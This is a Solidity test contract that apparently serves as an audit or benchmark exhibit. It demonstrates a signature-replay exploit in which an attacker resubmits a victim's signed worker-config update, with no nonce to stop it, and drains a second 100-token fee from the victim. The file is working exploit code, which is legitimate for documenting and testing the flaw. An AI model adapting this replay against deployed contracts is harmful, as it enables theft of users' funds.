// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_439_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address bob = vm.addr(0xA11CE);
        address attacker = address(0xBEEF);

        _victim(bob);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        mockToken.mint(bob, 1000e18);
        vm.prank(bob);
        mockToken.approve(address(blueprint), type(uint256).max);

        (bytes32 pid, bytes32 requestID) = _createAgentForBob(bob);
        string memory updated = "updatedConfig";
        bytes memory sig = _signUpdate(pid, updated);

        // Bob performs the legitimate first update.
        vm.prank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updated, sig);

        uint256 beforeBal = mockToken.balanceOf(bob);

        // Attacker replays the same signature; no nonce prevents reuse.
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, updated, sig);

        uint256 afterBal = mockToken.balanceOf(bob);
        assertEq(beforeBal - afterBal, 100e18, "replay did not charge victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _createAgentForBob(address bob) private returns (bytes32 pid, bytes32 requestID) {
        pid = keccak256("proj");
        string memory proposal = "proposal";
        string memory serverURL = "server";
        vm.prank(bob);
        requestID = blueprint.createAgentWithToken(
            pid, proposal, workerAddress, serverURL, address(mockToken)
        );
    }

    function _signUpdate(bytes32 pid, string memory updated) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updated, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        return abi.encodePacked(r, s, v);
    }
}
